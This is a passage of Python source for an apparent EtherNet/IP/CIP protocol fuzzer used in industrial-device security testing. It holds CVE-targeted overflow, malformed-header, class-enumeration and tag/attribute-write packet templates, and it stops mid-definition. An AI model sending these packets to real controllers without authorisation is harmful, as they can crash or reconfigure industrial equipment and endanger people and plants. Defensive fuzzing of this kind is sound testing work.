"""EtherNet/IP Protocol Fuzzer

Optimized for breadth-first coverage and early crash detection.
CVE targets: CVE-2024-45825, CVE-2024-40619, CVE-2024-2424, CVE-2024-10386/10387
"""

from typing import List

from boofuzz import SSLSocketConnection, Block, Byte, DWord, Group, QWord, Request, Size, Word

from oida.fuzz.core.base_fuzzer import BaseFuzzer, CommonState, RequestInfo
from oida.fuzz.core.connections import StatefulConnection
from oida.fuzz.core.connections.tcp import _create_permissive_ssl_context
from oida.fuzz.core.session.state_context import StateContext
from oida.fuzz.core.session.sequence import SequenceConfig, SequenceDirection
from oida.fuzz.core.session.state_machine import ProtocolState, StateMachine, StateType
from oida.fuzz.primitives.dynamic import DynamicDWord, SmartString, StringContext

import logging
import struct


class _WordPad(Size):
    """One zero byte when the measured block has an odd length, else nothing.

    CIP symbolic segments are padded to a 16-bit word boundary, so the pad
    must follow the (mutated) name length instead of being fixed.
    """

    def __init__(self, name=None, block_name=None, **kwargs):
        kwargs["fuzzable"] = False
        super().__init__(name=name, block_name=block_name, length=1, **kwargs)

    def encode(self, value, mutation_context):
        if self._recursion_flag:
            return b""
        n = self._length_of_target_block(mutation_context=mutation_context)
        return b"\x00" * (n % 2)


logger = logging.getLogger(__name__)


# EtherNet/IP Command Codes for quick coverage sweep
class EIPCommands:
    """EtherNet/IP Encapsulation Commands"""

    NOP = b"\x00\x00"  # 0x0000 - No operation
    LIST_SERVICES = b"\x04\x00"  # 0x0004 - List services
    LIST_IDENTITY = b"\x63\x00"  # 0x0063 - List identity
    LIST_INTERFACES = b"\x64\x00"  # 0x0064 - List interfaces
    REGISTER_SESSION = b"\x65\x00"  # 0x0065 - Register session
    UNREGISTER_SESSION = b"\x66\x00"  # 0x0066 - Unregister session
    SEND_RR_DATA = b"\x6f\x00"  # 0x006F - Send RR Data (CIP)
    SEND_UNIT_DATA = b"\x70\x00"  # 0x0070 - Send Unit Data
    INDICATE_STATUS = b"\x72\x00"  # 0x0072 - Indicate status
    CANCEL = b"\x73\x00"  # 0x0073 - Cancel


# CIP Service Codes
class CIPServices:
    """CIP Service Codes"""

    GET_ATTRIBUTES_ALL = 0x01
    SET_ATTRIBUTES_ALL = 0x02
    GET_ATTRIBUTE_LIST = 0x03
    SET_ATTRIBUTE_LIST = 0x04
    RESET = 0x05
    START = 0x06
    STOP = 0x07
    CREATE = 0x08
    DELETE = 0x09
    MULTIPLE_SERVICE = 0x0A
    APPLY_ATTRIBUTES = 0x0D
    GET_ATTRIBUTE_SINGLE = 0x0E
    SET_ATTRIBUTE_SINGLE = 0x10
    FIND_NEXT = 0x11
    READ_TAG = 0x4C
    WRITE_TAG = 0x4D
    READ_TAG_FRAGMENTED = 0x52
    WRITE_TAG_FRAGMENTED = 0x53
    FORWARD_OPEN = 0x54
    FORWARD_CLOSE = 0x4E
    READ_TEMPLATE = 0x50


class EIPSessionMixin:
    """RegisterSession logic shared by the plaintext and TLS connections.

    A session handle is bound to the TCP connection that registered it, so the
    handle used in SendRRData must come from the connection the fuzz traffic
    travels on. boofuzz reopens the connection per test case (and after
    resets), hence the handshake runs in every open(), not once at start-up.
    """

    _on_session = None

    def _perform_handshake(self) -> None:
        handle = 0
        # Transport failures (reset, timeout, peer closed) propagate so
        # open() can retry/abort. A reply that is present but rejected stays
        # a valid fuzz state (handle 0).
        # Encap header (command, length, handle, status, context, options)
        # + protocol version 1 and option flags 0.
        self._sock.sendall(struct.pack("<HHII8sIHH", 0x0065, 4, 0, 0, b"\x00" * 8, 0, 1, 0))
        resp = self._sock.recv(1024)
        if not resp:
            raise ConnectionError("RegisterSession: peer closed the connection")
        if len(resp) >= 24:
            cmd, _length, session, status = struct.unpack_from("<HHII", resp, 0)
            if cmd == 0x0065 and status == 0:
                handle = session
        if handle == 0:
            # Keep fuzzing the encapsulation layer; CIP requests will be rejected.
            logger.warning("RegisterSession rejected, using session handle 0")
        if self._on_session:
            self._on_session(handle)


class EIPSessionConnection(EIPSessionMixin, StatefulConnection):
    """Plaintext TCP connection that registers an EtherNet/IP session on open()."""

    def __init__(self, host, port, on_session=None, **kwargs):
        super().__init__(host, port, protocol_name="EIP", **kwargs)
        self._on_session = on_session


class EIPSessionTLSConnection(EIPSessionMixin, SSLSocketConnection):
    """TLS connection (CIP Security, tcp/2221) registering a session inside the channel.

    The base open() performs TCP connect plus the TLS handshake; RegisterSession
    then runs over the encrypted socket, so the handle is bound to this channel.
    """

    def __init__(self, host, port, on_session=None, **kwargs):
        super().__init__(host, port, **kwargs)
        self._on_session = on_session

    def open(self):
        super().open()
        try:
            self._perform_handshake()
        except Exception:
            super().close()
            raise


class EtherNetIPFuzzer(BaseFuzzer):
    """EtherNet/IP Protocol Fuzzer for industrial automation security testing

    Targets EtherNet/IP vulnerabilities including CIP service exploitation,
    tag manipulation, and device enumeration attacks.

    Optimization Strategy (Breadth-First):
    - Phase 1: Quick coverage sweep (~30 sec) - all commands/services once
    - Phase 2: High-crash tests (~3 min) - overflow, malformed headers
    - Phase 3: CVE-targeted writes (~3 min) - Write_Tag, Set_Attribute, Forward_Open
    - Phase 4: Boundary attacks (~3 min) - field boundaries, length mismatches
    - Phase 5: Everything else - reads, diagnostics, enumeration
    """

    PROTOCOL_OPTIONS = {
        "session_handle": {
            "type": int,
            "default": 0,
            "description": "Session handle for authenticated operations",
            "example": "0",
        },
        "enable_write": {
            "type": bool,
            "default": False,
            "description": "Enable write operations (risky for production devices)",
        },
        "cip_username": {
            "type": str,
            "default": "",
            "description": "CIP Security username for authentication fuzzing",
            "example": "admin",
        },
        "cip_password": {
            "type": str,
            "default": "",
            "description": "CIP Security password for authentication fuzzing",
            "example": "password123",
        },
        "enable_auth": {
            "type": bool,
            "default": False,
            "description": "Enable CIP Security authentication fuzzing",
        },
    }

    def __init__(self, config, connection_factory=None):
        # State tracking for RegisterSession handshake
        self.session_handle = 0
        self.session_established = False

        # StateContext for carrying state between transitions
        self._state_context = StateContext()

        # Sequence manager for sender context tracking
        seq_mgr = self._state_context.get_sequence_manager("enip")
        seq_mgr.add_sequence(
            SequenceConfig(
                name="sender_context",
                initial=1,
                increment=1,
                max_value=0xFFFFFFFF,
                direction=SequenceDirection.SEND,
                wrap_behavior="modulo",
                fuzzable=True,
            )
        )

        super().__init__(config, connection_factory)

    @classmethod
    def get_request_definitions(cls) -> List[RequestInfo]:
        """Get static request definitions for --list-requests"""
        return [
            # Phase 1: Quick coverage
            RequestInfo(
                "EIP_Baseline",
                "Quick command sweep (10 commands) + CIP services",
                "baseline",
                requires_state="CONNECTED",
            ),
            # Phase 2: High-crash tests
            RequestInfo(
                "EIP_Overflow",
                "Malformed packets, buffer overflow, length attacks",
                "overflow",
                requires_state=CommonState.ANY,
            ),
            RequestInfo(
                "EIP_Header_Malformed",
                "MBAP-style header attacks (CVE-2024-45825)",
                "protocol",
                requires_state=CommonState.ANY,
            ),
            # Phase 2b: CIP connection-management malformation
            RequestInfo(
                "EIP_ForwardClose_Malformed",
                "Malformed CIP Forward_Close, path-size vs EPATH mismatch (CVE-2025-7693)",
                "malformed",
                requires_state=CommonState.ANY,
            ),
            RequestInfo(
                "EIP_ForwardOpen_Malformed",
                "Forward_Open with oversized connection-path-size and network params",
                "overflow",
                requires_state=CommonState.ANY,
            ),
            RequestInfo(
                "EIP_ConnMgr_Path_Overflow",
                "Connection Manager request with oversized EPATH ending mid-segment",
                "overflow",
                requires_state=CommonState.ANY,
            ),
            RequestInfo(
                "EIP_Attribute_List_OOB",
                "Get/Set_Attribute_List with attribute_count > entries present "
                "(CVE-2022-43604 / CVE-2022-43605)",
                "overflow",
                requires_state=CommonState.ANY,
            ),
            # Phase 3: CVE-targeted writes
            RequestInfo(
                "EIP_Write_Operations",
                "Write_Tag, Set_Attribute, Forward_Open (CVE targets)",
                "write",
                requires_state="SESSION_REGISTERED",
            ),
            RequestInfo(
                "EIP_Program_Attack",
                "Program upload/download attacks",
                "write",
                requires_state="SESSION_REGISTERED",
            ),
            # Phase 4: Boundary attacks
            RequestInfo(
                "EIP_Boundary",
                "Field boundary testing (length, session, context)",
                "boundary",
                requires_state=CommonState.ANY,
            ),
            # Phase 5: Remaining tests
            RequestInfo(
                "EIP_Read_Operations",
                "Get_Attribute, Read_Tag, List_Identity",
                "read",
                requires_state="SESSION_REGISTERED",
            ),
            RequestInfo(
                "EIP_Session",
                "Session register/unregister, NOP",
                "session",
                requires_state="CONNECTED",
            ),
            RequestInfo(
                "EIP_Network_Objects",
                "TCP/IP and Ethernet Link objects",
                "read",
                requires_state="SESSION_REGISTERED",
            ),
            RequestInfo(
                "EIP_CIP_Security",
                "CIP Security authentication fuzzing",
                "auth",
                requires_state="SESSION_REGISTERED",
            ),
            RequestInfo(
                "CIP_Class_Enumeration",
                "Well-known + vendor-reserved CIP class IDs (0x01..0x110)",
                "enumeration",
                requires_state="SESSION_REGISTERED",
            ),
        ]

    def _create_socket(self):
        """Create TCP socket for EtherNet/IP communication (typically port 44818)"""
        if getattr(self.config, "tls_enabled", False):
            return EIPSessionTLSConnection(
                self.config.target_ip,
                self.config.target_port or 44818,
                on_session=self._set_session_handle,
                sslcontext=_create_permissive_ssl_context(),
                **self._timeout_overrides(),
            )
        return EIPSessionConnection(
            self.config.target_ip,
            self.config.target_port or 44818,
            on_session=self._set_session_handle,
            **self._timeout_overrides(),
        )

    def _set_session_handle(self, handle: int) -> None:
        """Adopt the handle registered on the current fuzz connection."""
        self.session_handle = handle
        self.session_established = handle != 0
        self._state_context.set("session_handle", handle)

    def _define_state_machine(self) -> None:
        """Perform RegisterSession handshake and build state machine.

        EtherNet/IP requires RegisterSession (command 0x0065) to obtain a
        session handle before CIP operations can be performed.
        """
        import socket
        import struct

        target_ip = self.config.target_ip
        target_port = self.config.target_port or 44818
        sock = None

        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(10)
            sock.connect((target_ip, target_port))
            if getattr(self.config, "tls_enabled", False):
                sock = _create_permissive_ssl_context().wrap_socket(sock, server_hostname=None)

            # Build RegisterSession packet (command 0x0065)
            # Encap header: command(2) + length(2) + session_handle(4) + status(4)
            #               + sender_context(8) + options(4) = 24 bytes
            # Data: protocol_version(2) + options_flags(2) = 4 bytes
            register_packet = struct.pack(
                "<HH I I 8s I HH",
                0x0065,  # Command: RegisterSession
                4,  # Length: 4 bytes of data
                0x00000000,  # Session Handle (0 for registration)
                0x00000000,  # Status
                b"\x00" * 8,  # Sender Context
                0x00000000,  # Options
                1,  # Protocol Version
                0,  # Options Flags
            )
            sock.send(register_packet)
            response = sock.recv(1024)

            if len(response) >= 8:
                resp_command = struct.unpack_from("<H", response, 0)[0]
                resp_session = struct.unpack_from("<I", response, 4)[0]
                resp_status = struct.unpack_from("<I", response, 8)[0]

                if resp_command == 0x0065 and resp_status == 0 and resp_session != 0:
                    self.session_handle = resp_session
                    self.session_established = True
                    self._state_context.set("session_handle", self.session_handle)
                    self.log.display(
                        f"[EIP] RegisterSession OK - handle: 0x{self.session_handle:08X}"
                    )
                else:
                    self.log.warning(
                        f"[EIP] RegisterSession failed: "
                        f"cmd=0x{resp_command:04X} status=0x{resp_status:08X}"
                    )
            else:
                self.log.warning("[EIP] RegisterSession response too short")

        except socket.timeout:
            self.log.warning("[EIP] RegisterSession timed out, using defaults")
        except Exception as e:
            self.log.warning(f"[EIP] RegisterSession failed: {e}")
        finally:
            if sock:
                try:
                    sock.close()
                except Exception as e:
                    logger.debug(f"sock.close(): {e}")

        # Define state machine
        connected = ProtocolState(
            name="CONNECTED",
            state_type=StateType.CONNECTION,
            description="TCP connection established",
        )
        session_registered = ProtocolState(
            name="SESSION_REGISTERED",
            validation=self._validate_session,
            requires=["CONNECTED"],
            description="EtherNet/IP session registered with valid handle",
        )

        self.state_machine = StateMachine(
            initial_state=connected,
            states=[connected, session_registered],
            context=self._state_context,
        )

        if self.session_established:
            self.state_machine.transition_to("SESSION_REGISTERED")

        self.log.display(
            f"[EIP] State machine initialized: {self.state_machine.get_current_state_name()}"
        )

    def _validate_session(self) -> bool:
        """Check if session handle is valid."""
        return self.session_handle != 0 and self.session_established

    def _session_handle_value(self) -> int:
        """Return current session handle from state context.

        Used as the value_func for DynamicDWord fields so all requests
        automatically pick up the handle obtained during RegisterSession.
        """
        return self._state_context.get("session_handle", 0)

    def _define_protocol(self) -> None:
        """Define EtherNet/IP protocol structure with vulnerability patterns.

        Optimized request ordering for breadth-first coverage:
        - Phase 1: Quick command/service sweep (all operations once)
        - Phase 2: High-crash tests (overflow, malformed)
        - Phase 3: CVE-targeted writes (Write_Tag, Set_Attribute)
        - Phase 4: Boundary attacks
        - Phase 5: Everything else
        """

        # ================================================================
        # PHASE 1: QUICK COVERAGE SWEEP (~30 seconds)
        # Touch all EIP commands and CIP services once for maximum breadth
        # ================================================================

        # Quick EIP Command Sweep - All 10 encapsulation commands once
        quick_eip_coverage = Request(
            "Quick_EIP_Coverage",
            children=(
                Block(
                    "EIP_Header_Quick",
                    children=(
                        Group(
                            "Command",
                            values=[
                                EIPCommands.NOP,
                                EIPCommands.LIST_SERVICES,
                                EIPCommands.LIST_IDENTITY,
                                EIPCommands.LIST_INTERFACES,
                                EIPCommands.REGISTER_SESSION,
                                EIPCommands.UNREGISTER_SESSION,
                                EIPCommands.SEND_RR_DATA,
                                EIPCommands.SEND_UNIT_DATA,
                                EIPCommands.INDICATE_STATUS,
                                EIPCommands.CANCEL,
                            ],
                        ),
                        Word("Length", 0x0000, endian="<", fuzzable=False),
                        DynamicDWord(
                            "Session_Handle", self._session_handle_value, endian="<", fuzzable=False
                        ),
                        DWord("Status", 0x00000000, endian="<", fuzzable=False),
                        QWord("Context", 0x0000000000000000, endian="<", fuzzable=False),
                        DWord("Options", 0x00000000, endian="<", fuzzable=False),
                    ),
                ),
            ),
        )

        # Quick CIP Service Sweep - CIP services once.
        # Read-only services always run; state-changing/destructive services
        # (RESET/START/STOP/CREATE/DELETE/SET_*/WRITE_*/FORWARD_OPEN/
        # APPLY_ATTRIBUTES) are gated behind --enable-write, mirroring the
        # Phase-3 write requests so the baseline sweep cannot silently bypass
        # the safety gate.
        quick_cip_enable_write = self.config.get_option("enable_write", False)
        # Mutating the Service byte of a read-only request would reach Reset (0x05),
        # Stop (0x07), Delete (0x09), Set_* ... so it is only fuzzable with the opt-in.
        svc_fuzzable = quick_cip_enable_write
        quick_cip_services = [
            bytes([CIPServices.GET_ATTRIBUTES_ALL]),
            bytes([CIPServices.GET_ATTRIBUTE_LIST]),
            bytes([CIPServices.MULTIPLE_SERVICE]),
            bytes([CIPServices.GET_ATTRIBUTE_SINGLE]),
            bytes([CIPServices.FIND_NEXT]),
            bytes([CIPServices.READ_TAG]),
            bytes([CIPServices.READ_TAG_FRAGMENTED]),
            bytes([CIPServices.FORWARD_CLOSE]),
            bytes([CIPServices.READ_TEMPLATE]),
        ]
        if quick_cip_enable_write:
            quick_cip_services += [
                bytes([CIPServices.SET_ATTRIBUTES_ALL]),
                bytes([CIPServices.SET_ATTRIBUTE_LIST]),
                bytes([CIPServices.RESET]),
                bytes([CIPServices.START]),
                bytes([CIPServices.STOP]),
                bytes([CIPServices.CREATE]),
                bytes([CIPServices.DELETE]),
                bytes([CIPServices.APPLY_ATTRIBUTES]),
                bytes([CIPServices.SET_ATTRIBUTE_SINGLE]),
                bytes([CIPServices.WRITE_TAG]),
                bytes([CIPServices.WRITE_TAG_FRAGMENTED]),
                bytes([CIPServices.FORWARD_OPEN]),
            ]
        quick_cip_coverage = Request(
            "Quick_CIP_Coverage",
            children=(
                Block(
                    "EIP_Encap_Header_CIP",
                    children=(
                        Word("Command", 0x006F, endian="<", fuzzable=False),
                        Size(
                            "Length",
                            block_name="CIP_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord(
                            "Session_Handle", self._session_handle_value, endian="<", fuzzable=False
                        ),
                        DWord("Status", 0x00000000, endian="<", fuzzable=False),
                        QWord("Context", 0x0000000000000000, endian="<", fuzzable=False),
                        DWord("Options", 0x00000000, endian="<", fuzzable=False),
                    ),
                ),
                Block(
                    "CIP_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<", fuzzable=False),
                        Word("Timeout", 0x0000, endian="<", fuzzable=False),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<", fuzzable=False),
                                Word("Address_Type", 0x0000, endian="<", fuzzable=False),
                                Word("Address_Length", 0x0000, endian="<", fuzzable=False),
                                Word("Data_Type", 0x00B2, endian="<", fuzzable=False),
                                Word("Data_Length", 0x0006, endian="<", fuzzable=False),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Group(
                                    "Service",
                                    values=quick_cip_services,
                                ),
                                Byte("Request_Path_Size", 0x02, fuzzable=False),
                                Byte("Class_Segment", 0x20, fuzzable=False),
                                # Class/instance VALUE bytes are default-fuzzable
                                # per ref/ethernetip/cve_patterns.json#enip-cip-path-encoding
                                Byte("Class_ID", 0x01),
                                Byte("Instance_Segment", 0x24, fuzzable=False),
                                Byte("Instance_ID", 0x01),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # CIP Class Enumeration - Iterate well-known CIP object classes
        # See ref/ethernetip/cve_patterns.json#enip-class-enumeration
        # Uses 16-bit class segment (0x21 0x00) so a single Group can hold
        # both standard 8-bit class IDs and vendor-reserved 16-bit IDs.
        cip_class_enumeration = Request(
            "CIP_Class_Enumeration",
            children=(
                Block(
                    "EIP_Encap_Header_ClassEnum",
                    children=(
                        Word("Command", 0x006F, endian="<", fuzzable=False),
                        Size(
                            "Length",
                            block_name="CIP_ClassEnum_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord(
                            "Session_Handle",
                            self._session_handle_value,
                            endian="<",
                            fuzzable=False,
                        ),
                        DWord("Status", 0x00000000, endian="<", fuzzable=False),
                        QWord("Context", 0x0000000000000000, endian="<", fuzzable=False),
                        DWord("Options", 0x00000000, endian="<", fuzzable=False),
                    ),
                ),
                Block(
                    "CIP_ClassEnum_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<", fuzzable=False),
                        Word("Timeout", 0x0000, endian="<", fuzzable=False),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<", fuzzable=False),
                                Word("Address_Type", 0x0000, endian="<", fuzzable=False),
                                Word("Address_Length", 0x0000, endian="<", fuzzable=False),
                                Word("Data_Type", 0x00B2, endian="<", fuzzable=False),
                                Word("Data_Length", 0x0008, endian="<", fuzzable=False),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte("Service", 0x01, fuzzable=False),  # Get_Attributes_All
                                Byte("Path_Size", 0x03, fuzzable=False),  # 3 words
                                Byte(
                                    "Class_Segment_16bit", 0x21, fuzzable=False
                                ),  # 16-bit logical class
                                Byte("Pad", 0x00, fuzzable=False),
                                Group(
                                    "ClassID",
                                    values=[
                                        b"\x01\x00",  # 0x0001 - Identity
                                        b"\x02\x00",  # 0x0002 - Message Router
                                        b"\x04\x00",  # 0x0004 - Assembly
                                        b"\x06\x00",  # 0x0006 - Connection Manager
                                        b"\xf4\x00",  # 0x00F4 - Port
                                        b"\xf5\x00",  # 0x00F5 - TCP/IP Interface
                                        b"\xf6\x00",  # 0x00F6 - Ethernet Link
                                        b"\xac\x00",  # 0x00AC - Vendor-defined
                                        b"\x00\x01",  # 0x0100 - Vendor-reserved
                                        b"\x01\x01",  # 0x0101 - Vendor-reserved
                                        b"\x10\x01",  # 0x0110 - Vendor-reserved
                                    ],
                                ),
                                Byte("Instance_Segment", 0x24, fuzzable=False),
                                Byte("Instance_ID", 0x01, fuzzable=False),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # ================================================================
        # PHASE 2: HIGH-CRASH TESTS (~3 minutes)
        # Buffer overflows, malformed headers - highest crash potential
        # CVE-2024-45825, CVE-2024-40619: Malformed CIP packets
        # ================================================================

        # Malformed EtherNet/IP Packet (Buffer Overflow) - MOVED TO TOP
        malformed = Request(
            "EIP_Malformed_Packet",
            children=(
                Block(
                    "EIP_Malformed_Header",
                    children=(
                        Word("Command_Malformed", 0xFFFF, endian="<"),
                        Word("Length_Malformed", 0xFFFF, endian="<"),
                        DWord("Session_Malformed", 0xFFFFFFFF, endian="<"),
                        DWord("Status_Malformed", 0xFFFFFFFF, endian="<"),
                        QWord("Context_Malformed", 0xFFFFFFFFFFFFFFFF, endian="<"),
                        DWord("Options_Malformed", 0xFFFFFFFF, endian="<"),
                    ),
                ),
                SmartString("Overflow_Payload", "A" * 256, max_len=1024),
            ),
        )

        # Length field overflow attacks (CVE-2024-45825 pattern)
        length_overflow = Request(
            "EIP_Length_Overflow",
            children=(
                Block(
                    "EIP_Header_LenOvf",
                    children=(
                        Word("Command", 0x006F, endian="<", fuzzable=False),
                        Group(
                            "Length_Overflow",
                            values=[
                                b"\x00\x40",  # 64 bytes (borderline)
                                b"\x00\x64",  # 100 bytes
                                b"\x00\xc8",  # 200 bytes
                                b"\x01\x00",  # 256 bytes
                                b"\x04\x00",  # 1024 bytes
                                b"\x10\x00",  # 4096 bytes
                                b"\xff\xff",  # Maximum (65535)
                            ],
                        ),
                        DynamicDWord(
                            "Session_Handle", self._session_handle_value, endian="<", fuzzable=False
                        ),
                        DWord("Status", 0x00000000, endian="<", fuzzable=False),
                        QWord("Context", 0x0000000000000000, endian="<", fuzzable=False),
                        DWord("Options", 0x00000000, endian="<", fuzzable=False),
                    ),
                ),
                Group(
                    "Overflow_Data",
                    values=[
                        b"A" * 64,
                        b"A" * 100,
                        b"A" * 200,
                        b"A" * 256,
                        b"A" * 512,
                    ],
                ),
            ),
        )

        # Command code fuzzing with overflow payloads
        command_overflow = Request(
            "EIP_Command_Overflow",
            children=(
                Block(
                    "EIP_Header_CmdOvf",
                    children=(
                        Group(
                            "Invalid_Command",
                            values=[
                                b"\x00\x01",  # Invalid
                                b"\x00\x02",  # Invalid
                                b"\x00\x03",  # Invalid
                                b"\x67\x00",  # Invalid (after unregister)
                                b"\x68\x00",  # Invalid
                                b"\x71\x00",  # Invalid (between Send_Unit and Indicate)
                                b"\xff\x00",  # Invalid
                                b"\xff\xff",  # Maximum
                            ],
                        ),
                        Word("Length", 0x0100, endian="<", fuzzable=False),
                        DWord("Session_Handle", 0xFFFFFFFF, endian="<"),
                        DWord("Status", 0xFFFFFFFF, endian="<"),
                        QWord("Context", 0xFFFFFFFFFFFFFFFF, endian="<"),
                        DWord("Options", 0xFFFFFFFF, endian="<"),
                    ),
                ),
                SmartString("Overflow_Data", "B" * 256, max_len=512),
            ),
        )

        # Session handle boundary attacks
        session_overflow = Request(
            "EIP_Session_Overflow",
            children=(
                Block(
                    "EIP_Header_SessOvf",
                    children=(
                        Word("Command", 0x006F, endian="<", fuzzable=False),
                        Size(
                            "Length",
                            block_name="CIP_Data_SessOvf",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        Group(
                            "Session_Handle_Boundary",
                            values=[
                                b"\x00\x00\x00\x00",  # Zero
                                b"\x00\x00\x00\x01",  # Minimum valid
                                b"\x7f\xff\xff\xff",  # Maximum positive signed
                                b"\x80\x00\x00\x00",  # Sign bit
                                b"\xff\xff\xff\xfe",  # Maximum - 1
                                b"\xff\xff\xff\xff",  # Maximum
                            ],
                        ),
                        DWord("Status", 0x00000000, endian="<", fuzzable=False),
                        QWord("Context", 0x0000000000000000, endian="<", fuzzable=False),
                        DWord("Options", 0x00000000, endian="<", fuzzable=False),
                    ),
                ),
                Block(
                    "CIP_Data_SessOvf",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<", fuzzable=False),
                        Word("Timeout", 0x0000, endian="<", fuzzable=False),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<", fuzzable=False),
                                Word("Address_Type", 0x0000, endian="<", fuzzable=False),
                                Word("Address_Length", 0x0000, endian="<", fuzzable=False),
                                Word("Data_Type", 0x00B2, endian="<", fuzzable=False),
                                Word("Data_Length", 0x0008, endian="<", fuzzable=False),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte("Service", 0x0E, fuzzable=False),
                                Byte("Request_Path_Size", 0x03, fuzzable=False),
                                Byte("Class_Segment", 0x20, fuzzable=False),
                                # Class/instance/attribute VALUE bytes are default-fuzzable
                                # per ref/ethernetip/cve_patterns.json#enip-cip-path-encoding
                                Byte("Class_ID", 0x01),
                                Byte("Instance_Segment", 0x24, fuzzable=False),
                                Byte("Instance_ID", 0x01),
                                # Attribute_ID is an EPATH segment (0x30 <id>), not request data
                                Byte("Attribute_Segment", 0x30, fuzzable=False),
                                Byte("Attribute_ID", 0x01),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # CIP path length overflow (triggers buffer overflow in path parsing)
        cip_path_overflow = Request(
            "EIP_CIP_Path_Overflow",
            children=(
                Block(
                    "EIP_Encap_Header_PathOvf",
                    children=(
                        Word("Command", 0x006F, endian="<", fuzzable=False),
                        Size(
                            "Length",
                            block_name="CIP_Path_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord(
                            "Session_Handle", self._session_handle_value, endian="<", fuzzable=False
                        ),
                        DWord("Status", 0x00000000, endian="<", fuzzable=False),
                        QWord("Context", 0x0000000000000000, endian="<", fuzzable=False),
                        DWord("Options", 0x00000000, endian="<", fuzzable=False),
                    ),
                ),
                Block(
                    "CIP_Path_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<", fuzzable=False),
                        Word("Timeout", 0x0000, endian="<", fuzzable=False),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<", fuzzable=False),
                                Word("Address_Type", 0x0000, endian="<", fuzzable=False),
                                Word("Address_Length", 0x0000, endian="<", fuzzable=False),
                                Word("Data_Type", 0x00B2, endian="<", fuzzable=False),
                                Size(
                                    "Data_Length",
                                    block_name="CIP_Request_PathOvf",
                                    length=2,
                                    endian="<",
                                    inclusive=False,
                                    fuzzable=False,
                                ),
                            ),
                        ),
                        Block(
                            "CIP_Request_PathOvf",
                            children=(
                                Byte("Service", 0x0E, fuzzable=False),
                                Group(
                                    "Path_Size_Overflow",
                                    values=[
                                        b"\x40",  # 64 words = 128 bytes
                                        b"\x7f",  # 127 words = 254 bytes
                                        b"\x80",  # 128 words = 256 bytes (sign bit)
                                        b"\xff",  # 255 words = 510 bytes (maximum)
                                    ],
                                ),
                                # Oversized path data
                                SmartString("Path_Data", "\x20\x01\x24\x01" * 64, max_len=512),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # ================================================================
        # PHASE 3: CVE-TARGETED WRITE OPERATIONS (~3 minutes)
        # Write_Tag, Set_Attribute, Forward_Open - highest CVE relevance
        # CVE-2024-10386: Database manipulation (CRITICAL)
        # ================================================================

        # CIP Set Attribute Single (Configuration Manipulation)
        set_attribute = Request(
            "EIP_CIP_Set_Attribute",
            children=(
                Block(
                    "EIP_Encap_Header_SET_ATTR",
                    children=(
                        Word("Command", 0x006F, endian="<"),
                        Size(
                            "Length",
                            block_name="CIP_Set_Attribute_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord("Session_Handle", self._session_handle_value, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
                Block(
                    "CIP_Set_Attribute_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<"),
                        Word("Timeout", 0x0000, endian="<"),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<"),
                                Word("Address_Type", 0x0000, endian="<"),
                                Word("Address_Length", 0x0000, endian="<"),
                                Word("Data_Type", 0x00B2, endian="<"),
                                Size(
                                    "Data_Length",
                                    block_name="CIP_Request",
                                    length=2,
                                    endian="<",
                                    inclusive=False,
                                ),
                            ),
                        ),
                        Block(
                            "CIP_Request",
                            children=(
                                Byte("Service", 0x10),
                                Byte("Request_Path_Size", 0x03),
                                Byte("Class_Segment", 0x20),
                                Byte("Class_ID", 0x01),
                                Byte("Instance_Segment", 0x24),
                                Byte("Instance_ID", 0x01),
                                # Attribute_ID is an EPATH segment (0x30 <id>), not request data
                                Byte("Attribute_Segment", 0x30, fuzzable=False),
                                Byte("Attribute_ID", 0x07),
                                SmartString("New_Product_Name", "FUZZED", max_len=32),
                            ),
                        ),
                    ),
                ),
            ),
        )

        # CIP Write Tag Service (Tag Manipulation Attack)
        write_tag = Request(
            "EIP_CIP_Write_Tag",
            children=(
                Block(
                    "EIP_Encap_Header_WRITE_TAG",
                    children=(
                        Word("Command", 0x006F, endian="<"),
                        Size(
                            "Length",
                            block_name="CIP_Write_Tag_Data",
                            length=2,
                            endian="<",
                            inclusive=False,
                            fuzzable=False,
                        ),
                        DynamicDWord("Session_Handle", self._session_handle_value, endian="<"),
                        DWord("Status", 0x00000000, endian="<"),
                        QWord("Context", 0x0000000000000000, endian="<"),
                        DWord("Options", 0x00000000, endian="<"),
                    ),
                ),
                Block(
                    "CIP_Write_Tag_Data",
                    children=(
                        DWord("Interface_Handle", 0x00000000, endian="<"),
                        Word("Timeout", 0x0000, endian="<"),
                        Block(
                            "CPF_Header",
                            children=(
                                Word("Item_Count", 0x0002, endian="<"),
                                Word("Address_Type", 0x0000, endian="<"),
                                Word("Address_Length", 0x0000, endian="<"),
                                Word("Data_Type", 0x00B2, endian="<"),
                                Size(
                                    "Data_Length",
                                    block_name="CIP_Request",
                                    length=2,
                                    endian="<",
                                    inclusive=False,
